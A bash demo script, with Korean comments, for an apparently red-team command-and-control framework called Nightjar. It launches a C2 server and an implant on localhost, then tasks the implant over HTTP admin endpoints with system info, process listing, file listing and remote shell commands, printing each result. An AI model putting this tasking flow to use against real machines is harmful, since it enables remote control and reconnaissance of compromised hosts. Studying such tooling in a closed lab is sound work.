#!/usr/bin/env bash
# Nightjar 자동 시연 스크립트
#
# C2 서버 기동 → 임플란트 기동 → 명령 자동 전송 → 결과 출력
# 폐쇄망 데모용. HTTP (--no-tls) 로 돌린다.
#
# 사용: ./demo.sh
#   C2_PORT: C2 포트 (기본 8443)
#   C2_HOST: C2 IP (기본 127.0.0.1)

set -euo pipefail
cd "$(dirname "$0")/.."

C2_HOST="${C2_HOST:-127.0.0.1}"
C2_PORT="${C2_PORT:-8443}"
C2_URL="http://${C2_HOST}:${C2_PORT}"
PYTHON=".venv/bin/python"

[ -f "$PYTHON" ] || PYTHON="python3"

echo "=========================================="
echo "  Nightjar 자동 시연"
echo "  C2: ${C2_URL}"
echo "=========================================="

# ── 1. C2 서버 기동 ──────────────────────────────────────────────────
echo ""
echo "[1/5] C2 서버 기동..."
$PYTHON c2/server.py --host "$C2_HOST" --port "$C2_PORT" --no-tls &
C2_PID=$!
sleep 2

# C2 기동 확인
if ! curl -s "$C2_URL/admin/agents" > /dev/null 2>&1; then
    echo "[!] C2 서버 기동 실패"
    kill $C2_PID 2>/dev/null || true
    exit 1
fi
echo "    ✓ C2 서버 실행 중 (PID $C2_PID)"

# ── 2. 임플란트 기동 ─────────────────────────────────────────────────
echo ""
echo "[2/5] 임플란트 기동..."
$PYTHON implant/main.py --c2-url "$C2_URL" --agent-id demo-agent &
IMPLANT_PID=$!
sleep 3

# 에이전트 등록 확인
AGENTS=$(curl -s "$C2_URL/admin/agents")
if echo "$AGENTS" | grep -q "demo-agent"; then
    echo "    ✓ 임플란트 체크인 완료"
else
    echo "    [!] 임플란트 체크인 확인 중..."
    sleep 3
    AGENTS=$(curl -s "$C2_URL/admin/agents")
    if echo "$AGENTS" | grep -q "demo-agent"; then
        echo "    ✓ 임플란트 체크인 완료 (지연)"
    else
        echo "    [!] 임플란트 체크인 실패"
        kill $C2_PID $IMPLANT_PID 2>/dev/null || true
        exit 1
    fi
fi

# ── 3. 명령 시연 ─────────────────────────────────────────────────────
echo ""
echo "[3/5] 명령 시연..."

send_cmd() {
    local cmd="$1"
    local args="${2:-}"
    echo "    → ${cmd}"
    if [ -n "$args" ]; then
        curl -s -X POST "$C2_URL/admin/agents/demo-agent/command" \
            -H "Content-Type: application/json" \
            -d "{\"cmd\": \"${cmd}\", \"args\": ${args}}" > /dev/null
    else
        curl -s -X POST "$C2_URL/admin/agents/demo-agent/command" \
            -H "Content-Type: application/json" \
            -d "{\"cmd\": \"${cmd}\"}" > /dev/null
    fi
    sleep 3
}

# sysinfo
send_cmd "sysinfo"
sleep 2
echo "    ← sysinfo 응답:"
curl -s "$C2_URL/admin/agents/demo-agent/responses" | \
    $PYTHON -c "
import sys, json
resps = json.load(sys.stdin)
for r in resps:
    if r['cmd'] == 'sysinfo' and r['ok']:
        d = r['data']
        print(f'       OS: {d.get(\"os\",\"?\")}')
        print(f'       Host: {d.get(\"hostname\",\"?\")}')
        print(f'       User: {d.get(\"username\",\"?\")}')
        print(f'       IP: {d.get(\"ip\",\"?\")}')
        break
"

# proc_list
send_cmd "proc_list"
sleep 2
echo "    ← proc_list 응답:"
curl -s "$C2_URL/admin/agents/demo-agent/responses" | \
    $PYTHON -c "
import sys, json
resps = json.load(sys.stdin)
for r in resps:
    if r['cmd'] == 'proc_list' and r['ok']:
        procs = r['data'].get('processes', [])
        print(f'       프로세스 {len(procs)}개')
        for p in procs[:3]:
            print(f'         {p.get(\"name\",\"?\")} (pid={p.get(\"pid\",\"?\")})')
        break
"

# file_list (홈 디렉토리)
send_cmd "file_list" '{"path": ""}'
sleep 2
echo "    ← file_list 응답:"
curl -s "$C2_URL/admin/agents/demo-agent/responses" | \
    $PYTHON -c "
import sys, json
resps = json.load(sys.stdin)
for r in resps:
    if r['cmd'] == 'file_list' and r['ok']:
        entries = r['data'].get('entries', [])
        print(f'       파일/폴더 {len(entries)}개')
        for e in entries[:5]:
            t = '📁' if e.get('is_dir') else '📄'
            print(f'         {t} {e.get(\"name\",\"?\")}')
        break
"

# shell
send_cmd "shell" '{"cmd": "echo hello from nightjar"}'
sleep 2
echo "    ← shell 응답:"
curl -s "$C2_URL/admin/agents/demo-agent/responses" | \
    $PYTHON -c "
import sys, json
resps = json.load(sys.stdin)
for r in resps:
    if r['cmd'] == 'shell' and r['ok']:
        print(f'       stdout: {r[\"data\"].get(\"stdout\",\"?\").strip()}')
        break
"

# ── 4. 에이전트 요약 ─────────────────────────────────────────────────
echo ""
echo "[4/5] 에이전트 요약:"
curl -s "$C2_URL/admin/agents" | \
    $PYTHON -c "
import sys, json
agents = json.load(sys.stdin)
for a in agents:
    print(f'  {a[\"agent_id\"]}: {a[\"hostname\"]} ({a[\"os_info\"]})')
    print(f'    응답 {a[\"responses\"]}개, 파일 {len(a[\"files\"])}개')
"

# ── 5. 정리 ──────────────────────────────────────────────────────────
echo ""
echo "[5/5] 정리..."
kill $IMPLANT_PID 2>/dev/null || true
kill $C2_PID 2>/dev/null || true
wait $C2_PID 2>/dev/null || true
wait $IMPLANT_PID 2>/dev/null || true
echo "    ✓ 종료"

echo ""
echo "=========================================="
echo "  시연 완료"
echo "  웹 UI: ${C2_URL} (C2 실행 중일 때)"
echo "=========================================="
